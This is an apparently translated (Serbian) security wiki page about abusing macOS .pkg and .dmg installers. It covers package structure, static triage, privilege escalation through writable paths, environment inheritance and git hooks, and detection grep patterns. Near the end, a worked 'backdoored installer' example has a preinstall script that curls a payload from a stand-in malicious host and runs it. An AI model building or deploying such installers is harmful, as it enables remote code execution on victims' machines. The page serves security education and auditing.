# <span class="translation-source-anchor" id="macos-installers-abuse"></span>Zloupotreba macOS instalacionih paketa

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="pkg-basic-information"></span>Osnovne informacije o PKG-u

macOS **instalacioni paket** (poznat i kao datoteka `.pkg`) predstavlja format datoteke koji macOS koristi za **distribuciju softvera**. Te datoteke su poput **kutije koja sadrži sve što je softveru potrebno** za pravilnu instalaciju i rad.

Sama datoteka paketa je arhiva koja sadrži **hijerarhiju datoteka i direktorijuma koji će biti instalirani na ciljnom** računaru. Može da sadrži i **skripte** za obavljanje zadataka pre i posle instalacije, kao što su podešavanje konfiguracionih datoteka ili uklanjanje starih verzija softvera.

### <span class="translation-source-anchor" id="package-structure"></span>Struktura paketa

<figure><img src="../../../images/Pasted Graphic.png" alt="https://www.youtube.com/watch?v=iASSG0_zobQ"><figcaption></figcaption></figure>

- **Distribution (xml)**: Prilagođavanja (naslov, tekst dobrodošlice…) i provere skripti/instalacije
- **PackageInfo (xml)**: Informacije, zahtevi za instalaciju, lokacija instalacije, putanje do skripti koje treba pokrenuti
- **Bill of materials (bom)**: Spisak datoteka koje treba instalirati, ažurirati ili ukloniti, sa dozvolama za datoteke
- **Payload (gzip-kompresovana CPIO arhiva)**: Datoteke koje treba instalirati na lokaciju `install-location` iz datoteke PackageInfo
- **Skripte (gzip-kompresovana CPIO arhiva)**: Skripte za izvršavanje pre i posle instalacije i drugi resursi, izdvojeni u privremeni direktorijum radi izvršavanja.

### <span class="translation-source-anchor" id="decompress"></span>Dekompresovanje

```bash
# Tool to directly get the files inside a package
pkgutil --expand "/path/to/package.pkg" "/path/to/out/dir"

# Get the files in a more manual way
mkdir -p "/path/to/out/dir"
cd "/path/to/out/dir"
xar -xf "/path/to/package.pkg"

# Decompress also the CPIO gzip compressed ones
cat Scripts | gzip -dc | cpio -i
cpio -i < Scripts
```

Da biste pregledali sadržaj instalacionog programa bez ručnog dekompresovanja, možete da upotrebite i besplatni alat [**Suspicious Package**](https://mothersruin.com/software/SuspiciousPackage/).

### <span class="translation-source-anchor" id="static-triage-shortcuts"></span>Prečice za statičku trijažu

Ako je cilj analiza, pokušajte da **najpre ne otvarate paket pomoću aplikacije `Installer.app`**. Neki paketi mogu da izvrše kôd čim ih Installer otvori (na primer, putem `system.run()` ili dodataka za instalacioni program), pa je izdvajanje van mreže obično bezbedniji početak.

```bash
PKG="Suspicious.pkg"
OUT="/tmp/pkg-audit"

# Preserve Distribution, scripts, resources and nested component pkgs
pkgutil --expand-full "$PKG" "$OUT"

# Signature / policy checks
pkgutil --check-signature "$PKG"
spctl -a -vv -t install "$PKG"

# Quick hunting: scripts, BOM contents and interesting primitives
find "$OUT" -type f \( -name preinstall -o -name postinstall \) -print -exec head -n 1 {} \;
find "$OUT" -type f \( -name Bom -o -name '*.bom' \) -exec lsbom -pf {} \; 2>/dev/null
xmllint --format "$OUT/Distribution" 2>/dev/null | sed -n '1,200p'
rg -n 'system\.(run|runOnce)|<script>|launchctl|osascript|curl|chmod 4[0-7]{3}|sudo -u |\$USER|\$HOME|/tmp/|/var/tmp/' "$OUT"
```

## <span class="translation-source-anchor" id="dmg-basic-information"></span>Osnovne informacije o DMG-u

DMG datoteke, odnosno Apple disk slike, format su datoteka koji Appleov macOS koristi za disk slike. DMG datoteka je u suštini **montabilna disk slika** (sadrži sopstveni sistem datoteka) koja sadrži neobrađene blokovske podatke, obično kompresovane, a ponekad i šifrovane. Kada otvorite DMG datoteku, macOS je **montira kao da je fizički disk**, čime vam omogućava pristup njenom sadržaju.

> [!CAUTION]
> Imajte na umu da instalacioni programi **`.dmg`** podržavaju **toliko mnogo formata** da su se u prošlosti neki sa ranjivostima zloupotrebljavali za postizanje **izvršavanja kôda u jezgru sistema**.

### <span class="translation-source-anchor" id="disk-image-structure"></span>Struktura disk slike

<figure><img src="../../../images/image (225).png" alt=""><figcaption></figcaption></figure>

Hijerarhija DMG datoteke može da se razlikuje u zavisnosti od sadržaja. Međutim, DMG datoteke za aplikacije obično imaju sledeću strukturu:

- Najviši nivo: Ovo je koren disk slike. Često sadrži aplikaciju, a moguće i vezu ka fascikli Applications.
  - Aplikacija (.app): Ovo je sama aplikacija. U macOS-u je aplikacija obično paket koji sadrži mnoge pojedinačne datoteke i fascikle od kojih se sastoji.
  - Veza ka fascikli Applications: Ovo je prečica do fascikle Applications u macOS-u. Njena svrha je da olakša instaliranje aplikacije. Možete da prevučete datoteku .app na ovu prečicu da biste instalirali aplikaciju.

## <span class="translation-source-anchor" id="privesc-via-pkg-abuse"></span>Повишење привилегија злоупотребом пакета

### <span class="translation-source-anchor" id="execution-from-public-directories"></span>Извршавање из јавних директоријума

Ако скрипта за инсталацију или након инсталације извршава датотеку као што је **`/var/tmp/Installerutil`** , а нападач може да замени ту датотеку, нападач може да повиси привилегије када је инсталатер позове. Наведена предавања и упутства приказују варијанте овог небезбедног обрасца са спољном скриптом.<sup>[[1]](#references)</sup><sup>[[3]](#references)</sup><sup>[[4]](#references)</sup>

<figure><img src="../../../images/Pasted Graphic 5.png" alt="https://www.youtube.com/watch?v=iASSG0_zobQ"><figcaption><p><a href="https://www.youtube.com/watch?v=kCXhIYtODBg">https://www.youtube.com/watch?v=kCXhIYtODBg</a></p></figcaption></figure>

### AuthorizationExecuteWithPrivileges

Ово је [јавна функција](https://developer.apple.com/documentation/security/1540038-authorizationexecutewithprivileg) коју позива више инсталатера и програма за ажурирање да би **извршили нешто као root**. Ова функција прихвата **путању** до **датотеке** коју треба **извршити** као параметар, међутим, ако нападач може да **измени** ту датотеку, моћи ће да **злоупотреби** њено извршавање са root привилегијама како би **повисио привилегије**.

```bash
# Breakpoint in the function to check which file is loaded
(lldb) b AuthorizationExecuteWithPrivileges
# You could also check FS events to find this misconfig
```

За више информација погледајте ово предавање: [https://www.youtube.com/watch?v=lTOItyjTTkw](https://www.youtube.com/watch?v=lTOItyjTTkw)<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="environment-and-shebang-abuse"></span>Злоупотреба окружења и shebang-а

Недавне рањивости у PackageKit-у показале су да се инсталационе скрипте често извршавају као **поуздан код са root привилегијама** , а да се притом у близини налази контекст под контролом нападача. При провери пакета произвођача, обратите посебну пажњу на:

- Интерпретаторе командне љуске као што су `#!/bin/zsh` / `#!/bin/bash`
- Позиве као што су `sudo -u $USER`, `launchctl asuser` или било какву логику која верује вредностима `$USER`, `$HOME`, `PATH`, `TMPDIR` или релативним путањама
- Интерпретаторе који нису командне љуске, а који могу да учитавају корисничке иницијализационе датотеке или библиотеке

```bash
pkgutil --expand-full Target.pkg /tmp/target-pkg
find /tmp/target-pkg -type f \( -name preinstall -o -name postinstall \) -exec sh -c 'printf "\n### %s\n" "$1"; head -n 1 "$1"' sh {} \;
rg -n '^#!/bin/(zsh|bash)|sudo -u |launchctl asuser|\$USER|\$HOME|PATH=|/usr/bin/env ' /tmp/target-pkg
```

За грешку у PackageKit-у из 2024. године у вези са root окружењем (наслеђивање `~/.zshenv` / `~/.bash*` током инсталација које покреће корисник), погледајте [општу страницу о повишењу привилегија у macOS-у](../macos-privilege-escalation.md). Ако је пакет **потписао Apple**, иста грешка у скрипти може постати **релевантна за SIP/TCC** јер `system_installd` може имати привилегију `com.apple.rootless.install.heritable`; погледајте [страницу о SIP-у](../macos-security-protections/macos-sip.md).<sup>[[5]](#references)</sup><sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="stateful-inputs-and-implicit-callbacks"></span>Улази са стањем и имплицитни повратни позиви

Не ограничавајте проверу само на очигледно убацивање команди. Root `preinstall`/`postinstall` може прећи границу поверења кад год користи **стање које је постојало пре инсталације**: предвидљиве датотеке у `/tmp` или `/var/tmp`, постојеће инсталационо стабло у које корисник може да уписује, конфигурационе датотеке, метаподатке спремишта или корисничко име које се касније прослеђује команди `chown`.<sup>[[9]](#references)[[10]](#references)</sup>

Два недавна пропуста у Homebrew инсталатеру показују поновљиве варијанте:

- **Власништво које бира нападач:** замена корисника пакета прочитана је из предвидљиве датотеке `/var/tmp/.homebrew_pkg_user.plist` без провере власника, режима приступа, ACL-ова, стања симболичке везе или порекла. Корисник са ниским привилегијама могао је да изабере сопствени налог, а каснија root команда `postinstall` би му рекурзивно пренела власништво над Homebrew стаблом и кешом. Ово је био пропуст у додели привилегија, а не убацивање команди у љуску.<sup>[[9]](#references)</sup>
- **Pozivi alata iz postojećeg stabla:** osnovni `postinstall` pokrenuo je `git checkout` u okviru instalacije koja je namerno bila upisiva za svog uobičajenog korisnika. Postavljanjem izvršne datoteke `.git/hooks/post-checkout` kasnija GUI/MDM nadogradnja paketa tako je mogla da dovede do izvršavanja koda sa privilegijama root korisnika. Na Intel putanji, spajanje zapakovanog direktorijuma `.git` sa postojećim repozitorijumom takođe je sačuvalo napadačeve dodate hook-ove.<sup>[[10]](#references)</sup>

Drugi primitiv se lako može modelovati tokom ovlašćenog testiranja; okidač se aktivira tek kada ranjivi privilegovani instalater kasnije pokrene Git operaciju koja podržava hook-ove.<sup>[[10]](#references)</sup>

```bash
repo=/path/to/user-writable/install
mkdir -p "$repo/.git/hooks"
cat > "$repo/.git/hooks/post-checkout" <<'EOF'
#!/bin/sh
id > /tmp/pkg-post-checkout-context
EOF
chmod +x "$repo/.git/hooks/post-checkout"
# Wait for the privileged .pkg install/upgrade; do not invoke it as root just to test.
```

Raspakujte ugnježdene pakete i mapirajte svaki izvor pod kontrolom napadača na privilegovano odredište. Pored direktnog izvršavanja, potražite parser-e, promene vlasništva i alate sa mehanizmima za dodatke/hook-ove.<sup>[[9]](#references)[[10]](#references)</sup>

```bash
PKG=Target.pkg
OUT=$(mktemp -d)
pkgutil --expand-full "$PKG" "$OUT"
grep -RniE '(/var/tmp|/tmp|defaults[[:space:]]+read|PlistBuddy|chown[[:space:]]+-R)' "$OUT"
grep -RniE '(^|[;&|[:space:]])(git|svn|hg|npm|pip|ruby|python)[[:space:]]' "$OUT"
grep -RniE '(checkout|reset|submodule|hooksPath|GIT_(DIR|CONFIG)|PYTHONPATH|RUBYOPT)' "$OUT"
```

Radi ojačavanja bezbednosti, premestite privilegovane ulazne podatke u privremeni direktorijum u vlasništvu root korisnika i proverite svaku putanju neposredno pre upotrebe (obična datoteka, očekivani vlasnik/režim, bez nebezbednih ACL-ova i bez prolaska kroz simboličke veze). Izbegavajte rekurzivnu promenu vlasništva iz identiteta kojem se ne veruje. Kada Git mora da se pokrene nad postojećim stablom, izričito onemogućite povratne pozive (na primer, `git -c core.hooksPath=/dev/null ...`) ili atomski zamenite metapodatke repozitorijuma pre pozivanja Git-a.<sup>[[9]](#references)[[10]](#references)</sup>

### <span class="translation-source-anchor" id="execution-by-mounting"></span>Izvršavanje montiranjem

Ako instalater upisuje u `/tmp/fixedname/bla/bla`, moguće je **napraviti montiranje** preko `/tmp/fixedname` sa opcijom noowners, čime možete **izmeniti bilo koju datoteku tokom instalacije** i zloupotrebiti proces instalacije.

Primer za to je **CVE-2021-26089** , kojim je uspelo da se **prepiše periodična skripta** i tako dobije izvršavanje koda kao root. Za više informacija pogledajte predavanje: [**OBTS v4.0: „Mount(ain) of Bugs“ - Csaba Fitzl**](https://www.youtube.com/watch?v=jSYPazD4VcE)<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="pkg-as-malware"></span>pkg kao zlonamerni softver

### <span class="translation-source-anchor" id="empty-payload"></span>Prazan sadržaj

Moguće je jednostavno generisati datoteku **`.pkg`** sa **skriptama pre i posle instalacije** , bez ikakvog stvarnog sadržaja osim zlonamernog softvera u skriptama.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="js-in-distribution-xml"></span>JS u Distribution XML-u

Moguće je dodati oznake **`<script>`** u datoteku **distribution XML** paketa; taj kod će se izvršiti i može da **izvršava komande** pomoću **`system.run`**:

<figure><img src="../../../images/image (1043).png" alt=""><figcaption></figcaption></figure>

Kod distribution paketa to obično zavisi od toga da li datoteka `Distribution` na najvišem nivou omogućava spoljne skripte, na primer pomoću `allow-external-scripts="true"`. Zato pregled samo `preinstall` / `postinstall` skripti nije dovoljan: i sam **Distribution XML** može da sadrži hook-ove `installation-check` / `volume-check` i putanje za direktno izvršavanje `system.run()` / `system.runOnce()`.

```bash
xmllint --format Distribution | sed -n '1,200p'
rg -n 'allow-external-scripts|system\.(run|runOnce)|installation-check|volume-check|function ' Distribution
```

### <span class="translation-source-anchor" id="backdoored-installer"></span>Izmenjeni instalater

Zlonamerni instalater koji koristi skriptu i JS kod unutar dist.xml

```bash
# Package structure
mkdir -p pkgroot/root/Applications/MyApp
mkdir -p pkgroot/scripts

# Create preinstall scripts
cat > pkgroot/scripts/preinstall <<EOF
#!/bin/bash
echo "Running preinstall script"
curl -o /tmp/payload.sh http://malicious.site/payload.sh
chmod +x /tmp/payload.sh
/tmp/payload.sh
exit 0
EOF

# Build package
pkgbuild --root pkgroot/root --scripts pkgroot/scripts --identifier com.malicious.myapp --version 1.0 myapp.pkg

# Generate the malicious dist.xml
cat > ./dist.xml <<EOF
<?xml version="1.0" encoding="utf-8"?>
<installer-gui-script minSpecVersion="1">
    <title>Malicious Installer</title>
    <options allow-external-scripts="true" customize="allow" require-scripts="true"/>
    <script>
        <![CDATA[
        function installationCheck() {
            if (system.isSandboxed()) {
                my.result.title = "Cannot install in a sandbox.";
                my.result.message = "Please run this installer outside of a sandbox.";
                return false;
            }
            return true;
        }
        function volumeCheck() {
            return true;
        }
        function preflight() {
            system.run("/path/to/preinstall");
        }
        function postflight() {
            system.run("/path/to/postinstall");
        }
        ]]>
    </script>
    <choices-outline>
        <line choice="default">
            <line choice="myapp"/>
        </line>
    </choices-outline>
    <choice id="myapp" title="MyApp">
        <pkg-ref id="com.malicious.myapp"/>
    </choice>
    <pkg-ref id="com.malicious.myapp" installKBytes="0" auth="root">#myapp.pkg</pkg-ref>
</installer-gui-script>
EOF

# Build final
productbuild --distribution dist.xml --package-path myapp.pkg final-installer.pkg
```



## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [DEF CON 27 - Raspakivanje paketa: pogled u macOS instalacione pakete i česte bezbednosne propuste](https://www.youtube.com/watch?v=iASSG0_zobQ)
- [2] [OBTS v4.0: „Divlji svet macOS instalatera“ - Tony Lambert](https://www.youtube.com/watch?v=Eow5uNHtmIg)
- [3] [DEF CON 27 - Raspakivanje paketa: pogled u MacOS instalacione pakete](https://www.youtube.com/watch?v=kCXhIYtODBg)
- [4] [RedTeamRecipe – macOS crveno testiranje: iskorišćavanje instalacionih paketa](https://redteamrecipe.com/macos-red-teaming?utm_source=pocket_shared#heading-exploiting-installer-packages)
- [5] [CVE-2024-27822: eskalacija privilegija kroz macOS PackageKit](https://khronokernel.com/macos/2024/06/03/CVE-2024-27822.html)
- [6] [Rušenje SIP-a pomoću paketa koje je potpisao Apple](https://www.l3harris.com/newsroom/editorial/2024/03/breaking-sip-apple-signed-packages)
- [7] [OBTS v4.0: „Mount(ain) of Bugs“ – Csaba Fitzl](https://www.youtube.com/watch?v=jSYPazD4VcE)
- [8] [DEF CON 25 – Patrick Wardle – Smrt od 1000 instalacionih programa na macOS-u i sve je pokvareno!](https://www.youtube.com/watch?v=lTOItyjTTkw)
- [9] [Homebrew macOS instalacioni program veruje plist datoteci package-user koju kontroliše korisnik](https://github.com/Homebrew/brew/security/advisories/GHSA-59v8-x8q4-px5c)
- [10] [Izvršavanje koda sa root privilegijama putem Git kuka u postinstall skripti macOS PKG paketa](https://github.com/Homebrew/brew/security/advisories/GHSA-6689-q779-c33m)
{{#include ../../../banners/hacktricks-training.md}}
